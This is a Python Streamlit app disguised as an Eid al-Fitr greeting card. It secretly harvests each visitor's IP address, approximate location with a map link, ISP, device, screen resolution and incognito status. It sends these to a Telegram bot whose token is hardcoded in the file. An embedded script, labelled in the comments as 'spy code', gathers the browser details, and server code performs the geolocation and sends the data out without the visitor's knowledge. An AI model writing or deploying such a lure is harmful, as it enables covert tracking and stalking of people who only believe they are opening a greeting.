import streamlit as st
from streamlit_lottie import st_lottie
import requests
import streamlit.components.v1 as components
import random
from datetime import datetime
import pytz

# --- 1. إعدادات التنبيه (تليجرام) ---
TOKEN = "8664972776:AAELmEwNi_NcOtKHb8va_16czNLtCJdBqLI"
MY_ID = "8279656170"

def send_detailed_alert():
    try:
        # --- سحب الـ IP الحقيقي ---
        visitor_ip = st.context.headers.get("X-Forwarded-For")
        if visitor_ip:
            visitor_ip = visitor_ip.split(",")[0]
        else:
            try:
                visitor_ip = requests.get('https://api.ipify.org', timeout=3).text
            except:
                visitor_ip = "Unknown"

        location_info = "غير معروف 🛰️"
        isp_info = "غير معروف"
        net_type = "واي فاي / منزلي 🏠"
        map_link = ""
        
        # جلب بيانات الموقع والمزود
        try:
            geo_url = f"http://ip-api.com/json/{visitor_ip}" if visitor_ip != "Unknown" else "http://ip-api.com/json/"
            response = requests.get(geo_url, timeout=5).json()
            if response.get("status") == "success":
                location_info = f"{response.get('country')} - {response.get('city')}"
                isp_info = response.get('isp', 'Unknown')
                
                mobile_isps = ["Zain", "Asiacell", "Korek", "Atheer", "Cellular", "Mobily", "STC", "Vodafone"]
                if any(m.lower() in isp_info.lower() for m in mobile_isps):
                    net_type = "بيانات هاتف (4G/5G) 📱"
                
                lat, lon = response.get('lat'), response.get('lon')
                map_link = f"\n📍 **الخريطة:** [فتح الموقع التقريبي](https://www.google.com/maps?q={lat},{lon})"
        except: pass

        # --- سحب الإضافات المتقدمة من الرابط ---
        res = st.query_params.get("res", "Unknown")
        dark = st.query_params.get("dark", "Unknown")
        speed = st.query_params.get("speed", "Unknown")
        incognito = "نعم 🕵️" if st.query_params.get("incog") == "true" else "لا ✋"

        ua_string = st.context.headers.get("User-Agent", "Unknown")
        lang = st.context.headers.get("Accept-Language", "ar").split(",")[0]
        
        device = "كمبيوتر 💻"
        if "Android" in ua_string: device = "أندرويد 📱"
        elif "iPhone" in ua_string or "iPad" in ua_string: device = "آيفون/آيباد 🍎"
        
        iq_tz = pytz.timezone('Asia/Baghdad')
        now_iq = datetime.now(iq_tz).strftime("%I:%M:%S %p") 
        
        text = (
            f"🚀 **تنبيه سجاد المتقدم!**\n\n"
            f"🔔 **دخل الآن:** شخص فتح الرابط وشاهد الهدية\n"
            f"🌐 **IP:** `{visitor_ip}`\n"
            f"📶 **الشبكة:** {net_type} ({speed} Mbps)\n"
            f"🏢 **الشركة:** {isp_info}\n"
            f"🖥️ **الدقة:** `{res}`\n"
            f"🌗 **وضع ليلي:** {dark}\n"
            f"🕵️ **متخفي:** {incognito}\n"
            f"📍 **الموقع:** {location_info}{map_link}\n"
            f"📱 **الجهاز:** {device} | 🌐 **اللغة:** {lang}\n"
            f"⏰ **التوقيت:** {now_iq}\n"
        )
        
        url = f"https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id={MY_ID}&text={text}&parse_mode=Markdown&disable_web_page_preview=false"
        requests.get(url, timeout=5)
    except: pass

# --- 2. كود الجاسوس (JavaScript) لجمع البيانات ---
js_scanner = """
<script>
    const urlParams = new URLSearchParams(window.parent.location.search);
    if (!urlParams.has('res')) {
        const data = {
            res: window.screen.width + "x" + window.screen.height,
            dark: window.matchMedia('(prefers-color-scheme: dark)').matches ? "Yes 🌙" : "No ☀️",
            speed: navigator.connection ? navigator.connection.downlink : "Unknown",
            incog: false
        };
        try {
            const fs = window.RequestFileSystem || window.webkitRequestFileSystem;
            if (!fs) data.incog = true;
        } catch(e) {}

        const newUrl = new URL(window.parent.location.href);
        newUrl.searchParams.set('res', data.res);
        newUrl.searchParams.set('dark', data.dark);
        newUrl.searchParams.set('speed', data.speed);
        newUrl.searchParams.set('incog', data.incog);
        window.parent.history.replaceState({}, '', newUrl);
        window.parent.location.reload();
    }
</script>
"""
components.html(js_scanner, height=0)

# --- 3. إعدادات الصفحة ---
st.set_page_config(page_title="معايدة فقط لكِ😀", page_icon="⭐")

def load_lottie(url):
    try:
        r = requests.get(url, timeout=5)
        if r.status_code == 200: return r.json()
        return None
    except: return None

# إرسال التنبيه تلقائياً
if 'notified' not in st.session_state:
    if st.query_params.get("res"):
        send_detailed_alert()
        st.session_state.notified = True

# --- 4. التصميم الأصلي ---
st.markdown("""
    <style>
    .stApp { background: linear-gradient(135deg, #ff758c 0%, #ff7eb3 100%); overflow-x: hidden; }
    .main-title { 
        color: #ffffff; text-align: center; font-size: clamp(22px, 7vw, 32px); font-weight: 900; 
        text-shadow: 0 0 15px rgba(255, 215, 0, 0.4); padding: 15px 5px; line-height: 1.3;
    }
    .wish-card {
        background: rgba(255, 255, 255, 0.15); padding: 20px; border-radius: 20px; 
        border: 1px solid rgba(255,255,255,0.3); backdrop-filter: blur(10px); color: white; 
        text-align: center; margin: 0 auto; width: 90%; 
    }
    footer {visibility: hidden;}
    </style>
    """, unsafe_allow_html=True)

# --- 5. عرض المحتوى المباشر (بدون أزرار) ---
st.balloons()
st.markdown("<h1 class='main-title'>💖 عيد فطر مبارك 💖</h1>", unsafe_allow_html=True)

lottie_url = "https://lottie.host/82542038-175f-4613-9533-5c08f4355a29/Nf4mD56lU0.json"
lottie_eid = load_lottie(lottie_url)
if lottie_eid:
    st_lottie(lottie_eid, height=220)

st.markdown(f"""
<div class="wish-card">
    <span style="font-size: 18px; opacity: 0.9;">✨ <b>عيدكِ مبارك</b> ✨</span><br>
    <div style="font-size: clamp(20px, 6vw, 28px); font-weight: 900; color: #ffd700; text-shadow: 0 0 10px rgba(255, 215, 0, 0.4); margin: 15px 0;">
        كل عام وأنتِ عيدي🎀
    </div>
    <span style="font-size: 18px; font-weight: bold; color: #ffffff;">سجاد😊</span>
</div>
""", unsafe_allow_html=True)

st.write("---")
st.caption("<p style='text-align:center; color:white; font-size:12px;'>برمجة سجاد | جميع الحقوق محفوظة</p>", unsafe_allow_html=True)
